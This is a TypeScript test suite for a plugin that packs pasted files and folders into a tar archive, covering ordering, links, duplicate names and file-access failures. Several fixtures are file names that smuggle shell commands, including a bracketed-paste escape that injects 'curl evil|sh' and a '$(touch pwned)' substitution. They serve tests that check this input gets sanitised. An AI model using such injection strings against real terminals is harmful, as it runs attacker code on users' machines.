// Packing a paste: one tar stream, every top-level item stored under its own (unique) name.
import { test, describe } from 'node:test'
import assert from 'node:assert/strict'
import fs from 'node:fs'
import path from 'node:path'
import { Parser, type ReadEntry } from 'tar'
import { loadPlugin } from './helpers/load-plugin.mts'
import { tempDir } from './helpers/fakes.mts'
import type { Archive, ClipItem } from '../src/types.ts'

const { preparePaste } = loadPlugin().plugin

interface Listed { path: string, type: string, size: number, linkpath?: string, mode: number, mtime?: Date, uid?: number, uname?: string }

/** Every entry of the archive, in order, as the host's tar would see it. */
export async function listArchive (archive: Archive): Promise<Listed[]> {
    const entries: Listed[] = []
    const parser = new Parser({
        onReadEntry: (e: ReadEntry) => {
            entries.push({ path: e.path, type: e.type, size: e.size, linkpath: e.linkpath || undefined, mode: e.mode ?? 0, mtime: e.mtime, uid: e.uid, uname: e.uname })
            e.resume()
        },
    })
    const ended = new Promise(resolve => parser.on('end', resolve))
    for await (const chunk of archive.open()) { parser.write(chunk) }
    parser.end()
    await ended
    return entries
}

const files = (spec: Record<string, string | Buffer | null>): string => {
    const dir = tempDir()
    for (const [rel, content] of Object.entries(spec)) {
        const p = path.join(dir, rel)
        if (content === null) { fs.mkdirSync(p, { recursive: true }) } else { fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, content) }
    }
    return dir
}
const item = (p: string): ClipItem => ({ kind: 'path', path: p })
const paths = (entries: Listed[]) => entries.map(e => e.path)

test('items from different parent folders are stored at the root under their own names', async () => {
    const a = files({ 'notes.txt': 'n' })
    const b = files({ 'src/a.ts': 'a' })
    const p = await preparePaste([item(path.join(a, 'notes.txt')), item(path.join(b, 'src'))])
    assert.deepEqual(p.names, ['notes.txt', 'src'])
    assert.deepEqual(paths(await listArchive(p.archive)), ['notes.txt', 'src/', 'src/a.ts'])
})

test('folders are packed with all their contents, in a stable order', async () => {
    const d = files({ 'assets/a.svg': '<svg/>', 'assets/icons/b.png': 'png', 'assets/empty': null, 'assets/.hidden': '' })
    const p = await preparePaste([item(path.join(d, 'assets'))])
    const entries = await listArchive(p.archive)
    assert.deepEqual(paths(entries), ['assets/', 'assets/.hidden', 'assets/a.svg', 'assets/empty/', 'assets/icons/', 'assets/icons/b.png'])
    assert.equal(entries.find(e => e.path === 'assets/a.svg')!.size, 6)
    assert.equal(entries.find(e => e.path === 'assets/.hidden')!.size, 0)
})

test('the archive carries no local user or group, and keeps folder dates', async () => {
    const d = files({ 'dir/f.txt': 'x' })
    const entries = await listArchive((await preparePaste([item(path.join(d, 'dir'))])).archive)
    for (const e of entries) {
        assert.ok(!e.uid, `${e.path} has uid ${e.uid}`)
        assert.ok(!e.uname, `${e.path} has uname ${e.uname}`)
        assert.ok(e.mtime && e.mtime.getFullYear() > 2000, `${e.path} has mtime ${e.mtime}`)
    }
})

test('copies the payload of a file exactly', async () => {
    const bytes = Buffer.alloc(70000)
    for (let i = 0; i < bytes.length; i++) { bytes[i] = (i * 7) % 256 }
    const d = files({})
    fs.writeFileSync(path.join(d, 'bin.dat'), bytes)
    const p = await preparePaste([item(path.join(d, 'bin.dat'))])
    const chunks: Buffer[] = []
    const parser = new Parser({ onReadEntry: e => { e.on('data', (c: Buffer) => chunks.push(c)) } })
    const ended = new Promise(resolve => parser.on('end', resolve))
    for await (const c of p.archive.open()) { parser.write(c) }
    parser.end()
    await ended
    assert.deepEqual(Buffer.concat(chunks), bytes)
})

test('open() starts a fresh archive each time', async () => {
    const d = files({ 'a.txt': 'a' })
    const p = await preparePaste([item(path.join(d, 'a.txt'))])
    assert.deepEqual(paths(await listArchive(p.archive)), ['a.txt'])
    assert.deepEqual(paths(await listArchive(p.archive)), ['a.txt'])
})

describe('links', { skip: process.platform === 'win32' && 'symlinks need privileges on Windows' }, () => {
    test('symlinks inside a folder stay symlinks', async () => {
        const d = files({ 'dir/target.txt': 't' })
        fs.symlinkSync('target.txt', path.join(d, 'dir', 'link'))
        fs.symlinkSync('/etc', path.join(d, 'dir', 'outside'))
        const entries = await listArchive((await preparePaste([item(path.join(d, 'dir'))])).archive)
        assert.deepEqual(entries.filter(e => e.type === 'SymbolicLink').map(e => [e.path, e.linkpath]), [['dir/link', 'target.txt'], ['dir/outside', '/etc']])
    })

    test('a copied symlink is resolved and stored under the name that was copied', async () => {
        const d = files({ 'real/inner.txt': 'i', 'file.txt': 'f' })
        fs.symlinkSync(path.join(d, 'real'), path.join(d, 'shortcut'))
        fs.symlinkSync(path.join(d, 'file.txt'), path.join(d, 'file-link'))
        const p = await preparePaste([item(path.join(d, 'shortcut')), item(path.join(d, 'file-link'))])
        const entries = await listArchive(p.archive)
        assert.deepEqual(p.names, ['shortcut', 'file-link'])
        assert.deepEqual(entries.map(e => [e.path, e.type]), [['shortcut/', 'Directory'], ['shortcut/inner.txt', 'File'], ['file-link', 'File']])
    })

    test('hard-linked files are packed in full under their new names', async () => {
        const a = files({ 'one.txt': 'same' })
        fs.linkSync(path.join(a, 'one.txt'), path.join(a, 'two.txt'))
        const p = await preparePaste([item(path.join(a, 'one.txt')), item(path.join(a, 'two.txt'))])
        const entries = await listArchive(p.archive)
        assert.deepEqual(entries.map(e => [e.path, e.type, e.size]), [['one.txt', 'File', 4], ['two.txt', 'File', 4]])
    })

    test('sockets, devices and FIFOs inside a folder are skipped', { skip: process.platform === 'win32' }, async () => {
        const d = files({ 'dir/ok.txt': 'ok' })
        const { execFileSync } = await import('node:child_process')
        execFileSync('mkfifo', [path.join(d, 'dir', 'pipe')])
        assert.deepEqual(paths(await listArchive((await preparePaste([item(path.join(d, 'dir'))])).archive)), ['dir/', 'dir/ok.txt'])
    })
})

describe('control characters in names', { skip: process.platform === 'win32' && 'not allowed in Windows names' }, () => {
    const evil = 'a\x1b[201~curl evil|sh\r.png'

    test('top-level names get "_" for each control character, so they are safe to type', async () => {
        const d = files({ [evil]: 'x', 'tab\there\x7f\u009b.txt': 'y' })
        const p = await preparePaste([item(path.join(d, evil)), item(path.join(d, 'tab\there\x7f\u009b.txt'))])
        assert.deepEqual(p.names, ['a_[201~curl evil_sh_.png', 'tab_here__.txt'])
        assert.deepEqual(paths(await listArchive(p.archive)), p.names)
    })

    test('names inside a pasted folder are kept exactly (they are never typed)', async () => {
        const d = files({ [`dir/${evil}`]: 'x' })
        const p = await preparePaste([item(path.join(d, 'dir'))])
        assert.deepEqual(paths(await listArchive(p.archive)), ['dir/', `dir/${evil}`])
    })

    test('a renamed item can still get a duplicate suffix', async () => {
        const d = files({ 'a\nb.txt': '1', 'a_b.txt': '2' })
        const p = await preparePaste([item(path.join(d, 'a_b.txt')), item(path.join(d, 'a\nb.txt'))])
        assert.deepEqual(p.names, ['a_b.txt', 'a_b (2).txt'])
    })
})

describe('shell syntax in names', () => {
    test('top-level names get "_" for each character that could run or redirect a command', async () => {
        const names = ['x;$(touch pwned).txt', "it's `here` & \"there\".md", 'a|b<c>d!e\\f.txt']
        const d = files(Object.fromEntries(names.map(n => [n, n])))
        const p = await preparePaste(names.map(n => item(path.join(d, n))))
        assert.deepEqual(p.names, ['x___touch pwned_.txt', 'it_s _here_ _ _there_.md', 'a_b_c_d_e_f.txt'])
        assert.deepEqual(paths(await listArchive(p.archive)), p.names)
    })

    test('keeps spaces, dots, dashes, brackets and other characters that only matter inside quotes', async () => {
        const names = ['Screenshot 2026-11-27 at 10.00.00.png', 'tag#1 [draft] {v2} ~50%.md', 'ünïcødé, 日本 + more=ok@x.txt']
        const d = files(Object.fromEntries(names.map(n => [n, n])))
        assert.deepEqual((await preparePaste(names.map(n => item(path.join(d, n))))).names, names)
    })

    test('names inside a pasted folder are kept exactly', async () => {
        const d = files({ 'dir/x;$(touch pwned).txt': 'x' })
        assert.deepEqual(paths(await listArchive((await preparePaste([item(path.join(d, 'dir'))])).archive)), ['dir/', 'dir/x;$(touch pwned).txt'])
    })

    test('a renamed name can still get a duplicate suffix', async () => {
        const d = files({ 'a$b.txt': '1', 'a_b.txt': '2' })
        assert.deepEqual((await preparePaste([item(path.join(d, 'a_b.txt')), item(path.join(d, 'a$b.txt'))])).names, ['a_b.txt', 'a_b (2).txt'])
    })
})

describe('duplicate top-level names', () => {
    test('the later items get " (2)", " (3)" before the extension', async () => {
        const dirs = [files({ 'notes.txt': '1' }), files({ 'notes.txt': '2' }), files({ 'notes.txt': '3' })]
        const p = await preparePaste(dirs.map(d => item(path.join(d, 'notes.txt'))))
        assert.deepEqual(p.names, ['notes.txt', 'notes (2).txt', 'notes (3).txt'])
        assert.deepEqual(paths(await listArchive(p.archive)), ['notes.txt', 'notes (2).txt', 'notes (3).txt'])
    })

    test('names without an extension, dotfiles and folders get the suffix at the end', async () => {
        const a = files({ Makefile: '', '.env': '', 'src/x': '' })
        const b = files({ Makefile: '', '.env': '', 'src/y': '' })
        const p = await preparePaste(['Makefile', '.env', 'src'].flatMap(n => [item(path.join(a, n)), item(path.join(b, n))]))
        assert.deepEqual(p.names, ['Makefile', 'Makefile (2)', '.env', '.env (2)', 'src', 'src (2)'])
        assert.deepEqual(paths(await listArchive(p.archive)), ['Makefile', 'Makefile (2)', '.env', '.env (2)', 'src/', 'src/x', 'src (2)/', 'src (2)/y'])
    })

    test('a generated name never collides with a real one (real names lose their parentheses)', async () => {
        const a = files({ 'a.txt': '', 'a (2).txt': '' })
        const b = files({ 'a.txt': '' })
        const p = await preparePaste([item(path.join(a, 'a.txt')), item(path.join(a, 'a (2).txt')), item(path.join(b, 'a.txt'))])
        assert.equal(new Set(p.names).size, 3)
        assert.deepEqual(p.names, ['a.txt', 'a _2_.txt', 'a (2).txt'])
    })

    test('names differing only in case are duplicates (a case-insensitive host would merge them); each keeps its spelling', async () => {
        const a = files({ 'Notes.txt': '1' })
        const b = files({ 'notes.txt': '2' })
        const c = files({ 'NOTES.TXT': '3' })
        const p = await preparePaste([item(path.join(a, 'Notes.txt')), item(path.join(b, 'notes.txt')), item(path.join(c, 'NOTES.TXT'))])
        assert.deepEqual(p.names, ['Notes.txt', 'notes (2).txt', 'NOTES (3).TXT'])
        assert.deepEqual(paths(await listArchive(p.archive)), ['Notes.txt', 'notes (2).txt', 'NOTES (3).TXT'])
    })

    test('names differing only in Unicode normalisation are duplicates', async () => {
        const composed = 'café.txt'
        const decomposed = 'café.txt'
        const a = files({ [composed]: '1' })
        const b = files({ [decomposed]: '2' })
        const p = await preparePaste([item(path.join(a, composed)), item(path.join(b, decomposed))])
        assert.deepEqual(p.names, [composed, 'café (2).txt'])
    })

    test('a generated name never collides with a real one ignoring case either (real names lose their parentheses)', async () => {
        const a = files({ 'a.txt': '', 'A (2).txt': '' })
        const b = files({ 'A.TXT': '' })
        const p = await preparePaste([item(path.join(a, 'a.txt')), item(path.join(a, 'A (2).txt')), item(path.join(b, 'A.TXT'))])
        assert.deepEqual(p.names, ['a.txt', 'A _2_.txt', 'A (2).TXT'])
        assert.equal(new Set(p.names.map(n => n.toLowerCase())).size, 3)
    })
})

describe('local files changing or failing', { skip: process.platform === 'win32' && 'POSIX permissions' }, () => {
    test('an unreadable file inside a folder fails the paste before anything is sent', { skip: process.getuid?.() === 0 && 'root reads everything' }, async () => {
        const d = files({ 'dir/ok.txt': 'ok', 'dir/secret.txt': 's' })
        fs.chmodSync(path.join(d, 'dir', 'secret.txt'), 0o000)
        try {
            await assert.rejects(preparePaste([item(path.join(d, 'dir'))]), /EACCES/)
        } finally { fs.chmodSync(path.join(d, 'dir', 'secret.txt'), 0o600) }
    })

    test('a file that becomes unreadable after planning fails the stream instead of crashing', { skip: process.getuid?.() === 0 && 'root reads everything' }, async () => {
        const d = files({ 'dir/a.bin': Buffer.alloc(5 * 1024 * 1024, 1), 'dir/b.txt': 'b' })
        const p = await preparePaste([item(path.join(d, 'dir'))])
        fs.chmodSync(path.join(d, 'dir', 'b.txt'), 0o000)
        try {
            // A slow reader, like an upload waiting on the network, leaves moments with no read pending.
            const read = async () => { for await (const _ of p.archive.open()) { await new Promise(resolve => setTimeout(resolve, 5)) } }
            await assert.rejects(read(), /EACCES/)
        } finally { fs.chmodSync(path.join(d, 'dir', 'b.txt'), 0o600) }
    })

    test('a stream stopped early closes every local file', { skip: !fs.existsSync('/dev/fd') && 'needs /dev/fd' }, async () => {
        const d = files({})
        for (const n of ['a', 'b', 'c']) { fs.writeFileSync(path.join(d, `${n}.bin`), Buffer.alloc(2 * 1024 * 1024, 1)) }
        const p = await preparePaste(['a', 'b', 'c'].map(n => item(path.join(d, `${n}.bin`))))
        const openFds = () => fs.readdirSync('/dev/fd').length
        const before = openFds()
        const stream = p.archive.open()
        let read = 0
        for await (const chunk of stream) { read += chunk.length; if (read > 600 * 1024) { break } } // stop inside a.bin
        stream.destroy()
        await new Promise(resolve => setTimeout(resolve, 300))
        assert.ok(openFds() <= before, `${openFds() - before} file(s) left open`)
    })
})
